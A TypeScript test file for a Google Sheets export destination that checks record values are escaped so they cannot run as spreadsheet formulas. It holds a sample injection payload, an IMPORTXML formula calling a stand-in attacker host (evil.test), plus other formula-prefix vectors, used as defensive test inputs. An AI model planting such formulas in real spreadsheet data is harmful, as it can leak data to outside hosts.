import assert from 'node:assert/strict'
import { generateKeyPairSync } from 'node:crypto'
import test from 'node:test'
// @ts-expect-error This package compiles without Bun's types; `bun test` provides the module.
import { mock } from 'bun:test'
import * as sync from '@beaconhs/sync'
import type { DeliverContext, Item } from '../types'

let appended: unknown[][] = []
mock.module('@beaconhs/sync', () => ({
  ...sync,
  secureFetch: async (url: string, init: { body: string }) => {
    if (url.includes(':append'))
      appended = (JSON.parse(init.body) as { values: unknown[][] }).values
    return new Response(JSON.stringify({ access_token: 'token' }), { status: 200 })
  },
}))

const { sheetsDestination } = await import('./sheets')
const { privateKey } = generateKeyPairSync('rsa', { modulusLength: 2048 })
const serviceAccountJson = JSON.stringify({
  client_email: 'robot@example.test',
  private_key: privateKey.export({ type: 'pkcs8', format: 'pem' }),
})

async function cells(values: unknown[], item: Item, valueInputOption?: string) {
  const result = await sheetsDestination.deliver({
    tenantId: 'tenant',
    triggerKey: 'person.updated',
    subjectId: 'subject',
    config: { spreadsheetId: 'sheet', valueInputOption },
    secrets: { serviceAccountJson },
    mapping: { values },
    items: [item],
    retryRefs: [],
    priorRefs: [],
    log: () => {},
  } as unknown as DeliverContext)
  assert.equal(result.ok, true)
  return appended[0]
}

const attack = '=IMPORTXML("https://evil.test","//a")'

test('a record value is never read as a formula', async () => {
  for (const value of [attack, '+1 555 0100', '-1+2', '@SUM(A1)', '\t=1+1']) {
    assert.deepEqual(await cells(['{{v}}', 'Note: {{v}}'], { v: value }), [
      `'${value}`,
      `Note: ${value}`,
    ])
  }
  assert.deepEqual(await cells(['{{v}}'], { v: attack }, 'RAW'), [attack])
})

test('numbers, dates and formulas that the administrator wrote still work', async () => {
  const item = { hours: 7.5, change: '-3.5', day: '2026-12-27', name: 'A "B" C' }
  assert.deepEqual(
    await cells(
      ['{{hours}}', '{{change}}', '{{day}}', '=TODAY()', '="Hi {{name}}"&{{name}}&{{hours}}'],
      item,
    ),
    [7.5, '-3.5', '2026-12-27', '=TODAY()', '="Hi A ""B"" C"&"A ""B"" C"&7.5'],
  )
})
